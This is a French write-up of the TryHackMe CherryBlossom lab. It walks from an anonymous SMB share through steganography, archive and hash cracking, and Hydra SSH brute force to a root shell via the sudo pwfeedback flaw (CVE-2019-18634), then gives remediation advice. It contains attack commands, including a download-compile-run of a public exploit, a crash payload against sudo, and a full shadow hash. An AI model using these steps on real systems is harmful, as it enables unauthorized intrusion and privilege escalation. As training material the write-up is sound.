# Writeup – TryHackMe : CherryBlossom

## 1. Contexte et objectif

CherryBlossom est une machine TryHackMe de niveau intermédiaire qui met en scène un partage Samba mal configuré, une chaîne de stéganographie et de cracking d'archives, et une élévation de privilèges via une vulnérabilité connue de `sudo`. L'objectif est d'obtenir un shell `root` et de lire le flag final.

Ce writeup détaille chaque étape, les outils utilisés et les mesures de remédiation associées.

---

## 2. Reconnaissance initiale

### 2.1 Scan de ports

Un scan `nmap` complet révèle les services exposés :

```bash
nmap -sV -sC -p- <IP_CIBLE>
```

Services identifiés :

| Port | Service | Version |
|------|---------|---------|
| 22   | SSH     | OpenSSH |
| 139  | SMB     | Samba 4.7.6-Ubuntu |
| 445  | SMB     | Samba 4.7.6-Ubuntu |

SMB est le point d'entrée le plus probable. On l'énumère.

### 2.2 Énumération SMB

```bash
smbmap -H <IP_CIBLE>
```

Résultat :

```
Disk          Permissions   Comment
----          -----------   -------
Anonymous     READ ONLY     Anonymous File Server Share
IPC$          NO ACCESS     IPC Service (Samba 4.7.6-Ubuntu)
```

Le partage `Anonymous` est accessible sans authentification, en lecture seule. C'est la première mauvaise configuration : un partage anonyme ne devrait jamais exposer de fichiers sensibles.

### 2.3 Accès au partage

```bash
smbclient //<IP_CIBLE>/Anonymous -N
smb: \> ls
```

Un fichier `journal.png` est présent. On le télécharge :

```bash
smb: \> get journal.png
```

---

## 3. Stéganographie — analyse de `journal.png`

### 3.1 Vérification du fichier

```bash
file journal.png
strings -n 8 journal.png | less
```

`strings` ne révèle rien d'exploitable. Le fichier est bien un PNG valide. On passe aux outils de stéganographie.

### 3.2 Extraction avec `stegpy`

```bash
python3 -m pip install --user stegpy
stegpy journal.png
```

Résultat :

```
File _journal.zip successfully extracted from journal.png
```

Un fichier `_journal.zip` est extrait. Mais `file` indique :

```bash
file _journal.zip
# _journal.zip: JPEG image data
```

C'est un faux en-tête. L'analyse hexadécimale confirme :

```bash
xxd -l 16 _journal.zip
# 00000000: ffd8 ffd8 1400 0900 0800 3500 4a50 847d
```

Les quatre premiers octets `ff d8 ff d8` sont une signature JPEG, alors que la suite (`14 00 09 00 08 00 35 00 4a 50 ...`) correspond à un en-tête ZIP local avec un nom de fichier `Journal.ctz`.

---

## 4. Réparation de l'archive ZIP

Le fichier est un ZIP dont les quatre premiers octets ont été falsifiés pour tromper les outils automatiques. On les remplace par la signature correcte `50 4b 03 04` (`PK\x03\x04`).

### 4.1 Patch en Python

```python
data = open("_journal.zip", "rb").read()
open("journal_fixed.zip", "wb").write(b"PK\x03\x04" + data[4:])
```

### 4.2 Vérification et extraction

```bash
file journal_fixed.zip
# Zip archive data

unzip journal_fixed.zip
# extracting: Journal.ctz
```

---

## 5. Cracking de l'archive 7z

### 5.1 Identification du format

```bash
file Journal.ctz
# 7-zip archive data, version 0.4
```

Ce n'est pas un ZIP mais une archive **7z** chiffrée. La commande `zip2john` échoue logiquement. Il faut utiliser `7z2john`.

### 5.2 Génération du hash

```bash
../../../john-jumbo/run/7z2john.pl Journal.ctz > hash.txt
```

Sortie :

```
Journal.ctz:$7z$0$19$0$$16$...
```

### 5.3 Crack avec John

```bash
../../../john-jumbo/run/john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

Le mot de passe est trouvé :

```bash
../../../john-jumbo/run/john --show hash.txt
# Journal.ctz:rockyou
```

### 5.4 Extraction

```bash
7z x Journal.ctz -p<mot_de_passe>
```

Le fichier `Journal` est extrait. C'est un notebook **CherryTree** au format XML.

---

## 6. Analyse du notebook CherryTree

Le fichier contient deux sections principales :

### 6.1 Section « Diary »

Un journal intime signé « J » qui raconte :

- La création d'une wordlist nommée **cherry-blossom**, contenant près de 10 000 mots de passe « uniques » que J croit incassables.
- Des noms de proches : **Lily** (sa copine), **Anitta** (sa thérapeute), **Harry** (un ami), **J** (lui-même).

Ces informations fournissent une liste de noms d'utilisateurs à cibler.

### 6.2 Section « Work Stuff » — extraction de la wordlist

Le nœud `Wordlists` contient une balise `<encoded_png>` dont le contenu est du **base64**. Il ne s'agit pas d'une image mais du contenu de `cherry-blossom.list`.

```python
import re, base64

xml = open("Journal").read()
m = re.search(r'<encoded_png[^>]*filename="cherry-blossom\.list"[^>]*>(.*?)</encoded_png>',
              xml, re.DOTALL)
open("cherry-blossom.list", "wb").write(base64.b64decode(m.group(1).strip()))
```

La wordlist extraite contient plusieurs milliers de lignes.

---

## 7. Accès initial — brute force SSH

### 7.1 Identification de l'utilisateur

Les prénoms identifiés dans le journal (lily, anitta, harry) sont testés en priorité. La cible expose SSH sur le port 22.

### 7.2 Brute force avec Hydra

```bash
hydra -l lily -P cherry-blossom.list ssh://<IP_CIBLE>
```

Le mot de passe est trouvé :

```
[22][ssh] host: <IP_CIBLE>   login: lily   password: <mot_de_passe>
```

### 7.3 Connexion

```bash
ssh lily@<IP_CIBLE>
```

Une fois connecté, on énumère les utilisateurs locaux :

```bash
cat /etc/passwd
```

Le compte `johan` est identifié avec un hash SHA-512 crypt dans `/etc/shadow` (lisible ou extrait via un backup) :

```
johan:$6$zV7zbU1b$FomT/aM2UMXqNnqspi57K/hHBG8DkyACiV6ykYmxsZG.vLALyf7kjsqYjwW391j1bue2/.SVm91uno5DUX7ob0:18301:0:99999:7:::
```

### 7.4 Crack du hash

```bash
../../../john-jumbo/run/john --wordlist=cherry-blossom.list johanhash
../../../john-jumbo/run/john --show johanhash
```

Le mot de passe de `johan` est trouvé. On bascule sur ce compte :

```bash
su - johan
```

---

## 8. Élévation de privilèges — CVE-2019-18634

### 8.1 Enumération SUID

```bash
find / -perm -u=s -type f 2>/dev/null
```

Les binaires SUID listés sont globalement standards (`su`, `mount`, `pkexec`, `sudo`, `passwd`, `snap-confine`...). Aucun binaire exotique. La piste est donc `sudo`.

### 8.2 Identification de la vulnérabilité

```bash
sudo --version
```

La version installée est inférieure à 1.8.31 et l'option `pwfeedback` est active. Cela correspond à la **CVE-2019-18634** : un dépassement de tampon dans la lecture du mot de passe lorsque `pwfeedback` est activé, exploitable par un utilisateur local pour obtenir un shell root.

Un test confirme le comportement vulnérable :

```bash
perl -e 'print(("A" x 100 . "\x{00}") x 50)' | sudo -S /bin/bash
# Segmentation fault (core dumped)
```

### 8.3 Exploitation

Le PoC public de Saleem Rashid est utilisé. Il est compilé directement sur la cible pour éviter les incompatibilités de bibliothèque (l'exécution d'un binaire compilé sur un système plus récent échoue avec `GLIBC_2.34 not found`).

```bash
wget https://raw.githubusercontent.com/saleemrashid/sudo-cve-2019-18634/master/exploit.c
gcc -o exploit exploit.c
./exploit
```

Un shell `root` est obtenu.

### 8.4 Récupération du flag

```bash
cat /root/root.txt
```

---

## 9. Chaîne d'exploitation récapitulative

```
Partage SMB anonyme
  └── journal.png (stéganographie)
        └── _journal.zip (magic bytes falsifiés)
              └── Journal.ctz (7z chiffré, cassé par John)
                    └── Journal (CherryTree XML)
                          ├── Diary       → usernames : lily, anitta, harry, j
                          └── Wordlists   → cherry-blossom.list (base64)
                                ↓
                          Hydra SSH sur lily
                                ↓
                          Hash de johan cracké
                                ↓
                          su johan
                                ↓
                          CVE-2019-18634 (sudo pwfeedback)
                                ↓
                          root
```

Le point narratif du challenge est l'ironie de la situation : J a créé une wordlist pour éviter les attaques par dictionnaire, et c'est précisément cette wordlist qui permet de le pirater.

---

## 10. Remédiation

Chaque étape de la chaîne correspond à une faiblesse corrigeable.

### 10.1 Partage SMB anonyme

- **Désactiver les sessions anonymes** dans `smb.conf` :

```ini
[global]
  restrict anonymous = 2
  map to guest = never

[Anonymous]
  guest ok = no
  browseable = no
```

- Restreindre l'accès aux partages par adresse IP source ou par authentification.
- Auditer régulièrement la configuration Samba (`testparm`, revue des partages exposés).

### 10.2 Données sensibles sur un partage

- Ne jamais stocker de journaux intimes, notes personnelles ou fichiers de configuration sur un partage réseau accessible.
- Chiffrer les fichiers sensibles au repos (par exemple avec `gpg` ou un conteneur chiffré type LUKS).
- Mettre en place une politique de classification des données.

### 10.3 Stéganographie et faux en-têtes

- La stéganographie n'est pas une mesure de sécurité : elle ne doit jamais être utilisée pour protéger des secrets.
- Utiliser le chiffrement fort (AES-256) pour les fichiers sensibles plutôt que la dissimulation.

### 10.4 Archive 7z chiffrée avec mot de passe faible

- Utiliser un mot de passe fort et unique pour toute archive chiffrée (par exemple 20+ caractères générés aléatoirement).
- Préférer des solutions de gestion de secrets (Vault, KeePass) pour stocker les mots de passe d'archives.
- Éviter de nommer les archives avec des extensions trompeuses : cela ne protège en rien.

### 10.5 Wordlist utilisée comme source de mots de passe

- Ne jamais utiliser une liste de mots de passe, même « unique », comme source de credentials. Une liste finie est par définition énumérable.
- Imposer une politique de mots de passe robuste : longueur minimale (12+), complexité, et surtout vérification contre les listes de mots de passe compromis (par exemple via l'API Have I Been Pwned).
- Activer l'authentification à deux facteurs (2FA) sur SSH (`AuthenticationMethods publickey,password`).

### 10.6 Brute force SSH

- Désactiver l'authentification par mot de passe sur SSH (`PasswordAuthentication no`) et n'autoriser que les clés.
- Mettre en place `fail2ban` pour bannir les IP après plusieurs échecs.
- Restreindre l'accès SSH par adresse IP (pare-feu, `AllowUsers` dans `sshd_config`).
- Changer le port SSH ne remplace pas ces mesures mais réduit le bruit.

### 10.7 Hash SHA-512 crypt crackable

- Les hashes `/etc/shadow` doivent être protégés en lecture (`chmod 640 root:shadow`).
- Utiliser des algorithmes de hachage modernes et lents (yescrypt, Argon2) plutôt que SHA-512 crypt.
- Vérifier l'intégrité des fichiers sensibles avec AIDE ou Tripwire.

### 10.8 CVE-2019-18634 dans `sudo`

- **Mettre à jour `sudo`** vers une version ≥ 1.8.31 (idéalement la dernière stable).
- Désactiver `pwfeedback` dans `/etc/sudoers` :

```
Defaults !pwfeedback
```

- Restreindre les droits `sudo` au strict nécessaire (`visudo`, principe du moindre privilège).
- Surveiller les CVE `sudo` via un flux de veille (NVD, Debian Security Tracker, Ubuntu USN).

### 10.9 Bonnes pratiques générales

- Segmenter le réseau : les services internes (SMB, SSH) ne doivent pas être exposés inutilement.
- Appliquer une politique de mise à jour régulière (patch management).
- Réaliser des audits de configuration (CIS Benchmarks, Lynis).
- Former les utilisateurs aux bonnes pratiques de gestion des secrets.

---

## 11. Conclusion

CherryBlossom illustre une chaîne d'attaques réaliste : une mauvaise configuration SMB expose un fichier, la stéganographie ne fait que ralentir l'attaquant, une wordlist mal conçue devient une arme contre son auteur, et une version vulnérable de `sudo` permet l'escalade finale.

Chaque maillon de cette chaîne est indépendamment corrigeable. La leçon principale est qu'aucune couche de dissimulation (stéganographie, faux en-têtes, extension trompeuse) ne remplace une véritable politique de sécurité : chiffrement fort, moindre privilège, mises à jour régulières, et surveillance active.
